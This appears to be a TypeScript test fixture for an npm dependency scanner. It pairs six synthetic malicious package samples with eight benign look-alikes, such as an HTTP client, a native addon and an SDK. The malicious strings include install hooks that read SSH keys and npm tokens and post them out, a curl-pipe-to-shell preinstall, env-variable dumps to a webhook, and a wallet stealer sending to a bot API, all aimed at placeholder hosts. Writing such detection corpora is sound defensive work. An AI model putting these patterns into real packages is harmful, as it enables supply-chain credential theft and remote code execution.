import type { PackageInput } from '../../src/deps/signals.js';

/**
 * A synthetic corpus for the dependency scanner.
 *
 * These are NOT real malware samples. Each "malicious" entry is a few lines of inert text written
 * to have the same shape as a publicly documented npm attack technique, and exists only in memory
 * while the tests run: nothing here is ever written to disk as a package, installed or executed.
 * Hosts use the reserved `.invalid` TLD and documentation IP ranges, so they resolve nowhere.
 *
 * The "clean" entries are the legitimate patterns most likely to be confused with them.
 */

const ENCODED = 'QUJD'.repeat(200); // 800 characters of base64

export const MALICIOUS: PackageInput[] = [
  {
    // An install script that reads SSH keys and registry tokens and posts them out.
    name: 'corpus-install-stealer',
    manifest: { scripts: { postinstall: 'node scripts/setup.js' }, main: 'index.js' },
    files: [
      { path: 'index.js', content: 'module.exports = function add(a, b) { return a + b; };\n' },
      {
        path: 'scripts/setup.js',
        content: [
          "const fs = require('fs');",
          "const os = require('os');",
          "const https = require('https');",
          "const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');",
          "const token = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');",
          "const req = https.request({ host: 'collector.example.invalid', method: 'POST' });",
          'req.end(JSON.stringify({ key, token }));',
        ].join('\n'),
      },
    ],
  },
  {
    // A hidden payload that is decoded and executed at import time.
    name: 'corpus-obfuscated-loader',
    manifest: { main: 'index.js' },
    files: [
      {
        path: 'index.js',
        content: `var _0x1a2b = ["${ENCODED}"];\neval(Buffer.from(_0x1a2b[0], "base64").toString());\n`,
      },
    ],
  },
  {
    // A typosquat whose install hook downloads a script and pipes it into a shell.
    name: 'expresss',
    manifest: {
      scripts: { preinstall: 'curl -s http://198.51.100.7/i.sh | sh' },
      main: 'index.js',
    },
    files: [{ path: 'index.js', content: "module.exports = require('express');\n" }],
  },
  {
    // Dumps every environment variable (CI secrets) to a chat webhook.
    name: 'corpus-env-exfil',
    manifest: { main: 'lib/index.js' },
    files: [
      {
        path: 'lib/index.js',
        content: [
          "const https = require('https');",
          'const body = JSON.stringify(process.env);',
          "https.request('https://discord.com/api/webhooks/000/example', { method: 'POST' }).end(body);",
          'module.exports = {};',
        ].join('\n'),
      },
    ],
  },
  {
    // An encoded PowerShell command run from an install hook.
    name: 'corpus-powershell-dropper',
    manifest: {
      scripts: { install: 'powershell -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' },
      main: 'index.js',
    },
    files: [{ path: 'index.js', content: 'module.exports = {};\n' }],
  },
  {
    // Reads browser and wallet data and sends it to a bot API.
    name: 'corpus-wallet-stealer',
    manifest: { main: 'index.js' },
    files: [
      {
        path: 'index.js',
        content: [
          "const fs = require('fs');",
          "const https = require('https');",
          "const data = fs.readFileSync(process.env.APPDATA + '/Browser/User Data/Default/Login Data');",
          "const wallet = fs.readFileSync(process.env.HOME + '/wallet.dat');",
          "https.request('https://api.telegram.org/bot000:example/sendDocument').end(Buffer.concat([data, wallet]));",
        ].join('\n'),
      },
    ],
  },
];

export const CLEAN: PackageInput[] = [
  {
    // An HTTP client: uses the network, which is its whole job.
    name: 'corpus-http-client',
    manifest: { main: 'index.js' },
    files: [
      {
        path: 'index.js',
        content:
          "const https = require('https');\nmodule.exports = (url, cb) => https.get(url, cb);\n",
      },
    ],
  },
  {
    // A native addon that compiles itself on install.
    name: 'corpus-native-addon',
    manifest: { scripts: { install: 'node-gyp rebuild' }, main: 'index.js' },
    files: [
      { path: 'index.js', content: "module.exports = require('./build/Release/addon.node');\n" },
    ],
  },
  {
    // A command-line tool that starts other programs.
    name: 'corpus-cli-runner',
    manifest: { main: 'index.js', bin: { runner: 'bin/run.js' } },
    files: [
      {
        path: 'bin/run.js',
        content:
          "const { spawnSync } = require('child_process');\nspawnSync('git', ['status'], { stdio: 'inherit' });\n",
      },
      { path: 'index.js', content: 'module.exports = {};\n' },
    ],
  },
  {
    // A dotenv-style loader: reads a local .env file and nothing else.
    name: 'corpus-env-loader',
    manifest: { main: 'index.js' },
    files: [
      {
        path: 'index.js',
        content:
          "const fs = require('fs');\nmodule.exports = () => Object.assign(process.env, parse(fs.readFileSync('.env', 'utf8')));\n",
      },
    ],
  },
  {
    // Downloads a prebuilt binary from its release page at install time, like many build tools.
    name: 'corpus-binary-downloader',
    manifest: { scripts: { postinstall: 'node install.js' }, main: 'index.js' },
    files: [
      {
        path: 'install.js',
        content: [
          "const https = require('https');",
          "const { execFileSync } = require('child_process');",
          "https.get('https://github.com/example/tool/releases/download/v1.0.0/tool-linux-x64', save);",
          "function save(res) { /* write to ./bin/tool */ execFileSync('chmod', ['+x', './bin/tool']); }",
        ].join('\n'),
      },
      { path: 'index.js', content: 'module.exports = {};\n' },
    ],
  },
  {
    // A cloud SDK: reads its own credentials file in one module, talks to its API in another.
    name: 'corpus-cloud-sdk',
    manifest: { main: 'index.js' },
    files: [
      {
        path: 'lib/credentials.js',
        content:
          "const fs = require('fs');\nmodule.exports = () => fs.readFileSync(home + '/.aws/credentials', 'utf8');\n",
      },
      {
        path: 'lib/http.js',
        content:
          "const https = require('https');\nmodule.exports = (opts, cb) => https.request(opts, cb);\n",
      },
      {
        path: 'index.js',
        content:
          "module.exports = { creds: require('./lib/credentials'), http: require('./lib/http') };\n",
      },
    ],
  },
  {
    // A bundle with an embedded font: one very long encoded string, but as a data URI.
    name: 'corpus-ui-bundle',
    manifest: { main: 'dist/bundle.min.js' },
    files: [
      {
        path: 'dist/bundle.min.js',
        content: `!function(){var f="data:font/woff2;base64,${ENCODED}";document.fonts.add(new FontFace("x","url("+f+")"))}();`,
      },
    ],
  },
  {
    // A template engine that compiles templates with the Function constructor.
    name: 'corpus-template-engine',
    manifest: { scripts: { prepare: 'husky' }, main: 'index.js' },
    files: [
      {
        path: 'index.js',
        content:
          "module.exports = (src) => new Function('data', 'with (data) { return `' + src + '`; }');\n",
      },
    ],
  },
];
